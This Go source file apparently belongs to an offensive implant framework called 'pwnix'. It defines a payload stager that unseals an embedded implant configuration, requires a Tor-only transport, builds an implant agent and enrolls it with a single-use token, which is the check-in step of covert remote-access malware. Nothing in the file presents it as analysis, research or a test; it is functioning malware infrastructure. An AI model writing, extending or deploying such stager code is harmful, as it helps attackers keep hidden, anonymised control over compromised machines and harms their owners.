package payload

import (
	"context"
	"errors"
	"fmt"
	"strings"

	"pwnix/internal/implant"
)

// Stager loads a sealed implant config from a built payload header, constructs
// the in-process implant agent over the caller-provided Tor-only transport,
// and performs the enrollment handshake using a runtime token (never embedded).
type Stager struct {
	Agent *implant.Agent
	cfg   implant.Config
}

func NewStager(sealedConfig []byte, sealer implant.Sealer, transport implant.Transport, identity *implant.KeyPair) (*Stager, error) {
	if len(sealedConfig) == 0 {
		return nil, errors.New("payload: sealed config is required")
	}
	if sealer == nil {
		return nil, errors.New("payload: sealer is required")
	}
	if transport == nil {
		return nil, errors.New("payload: transport is required")
	}
	cfg, err := implant.OpenConfig(sealer, sealedConfig)
	if err != nil {
		return nil, err
	}
	if !cfg.TorOnly {
		return nil, errors.New("payload: stager requires tor_only config")
	}
	agent, err := implant.NewAgent(cfg, transport, identity, nil)
	if err != nil {
		return nil, err
	}
	return &Stager{Agent: agent, cfg: cfg}, nil
}

func NewStagerFromPayload(output []byte, sealer implant.Sealer, transport implant.Transport, identity *implant.KeyPair) (*Stager, error) {
	parsed, err := ParseOutput(output)
	if err != nil {
		return nil, err
	}
	return NewStager(parsed.SealedConfig, sealer, transport, identity)
}

// Handshake enrolls the stager using the runtime single-use token. Secret
// material is never logged or returned in errors.
func (s *Stager) Handshake(ctx context.Context, token string) error {
	if s == nil || s.Agent == nil {
		return errors.New("payload: stager is not configured")
	}
	if strings.TrimSpace(token) == "" {
		return errors.New("payload: enrollment token is required")
	}
	return s.Agent.Enroll(ctx, token)
}

func (s *Stager) SessionID() string {
	if s == nil || s.Agent == nil {
		return ""
	}
	return s.Agent.SessionID()
}

func (s *Stager) State() string {
	if s == nil || s.Agent == nil {
		return ""
	}
	return s.Agent.State()
}

func (s *Stager) Zero() {
	if s != nil && s.Agent != nil {
		s.Agent.Zero()
	}
}

func (s *Stager) ConfigSummary() string {
	if s == nil {
		return ""
	}
	return fmt.Sprintf("%s/%s tor_only=%t endpoints=%d", s.cfg.Platform, s.cfg.Architecture, s.cfg.TorOnly, len(s.cfg.Endpoints))
}
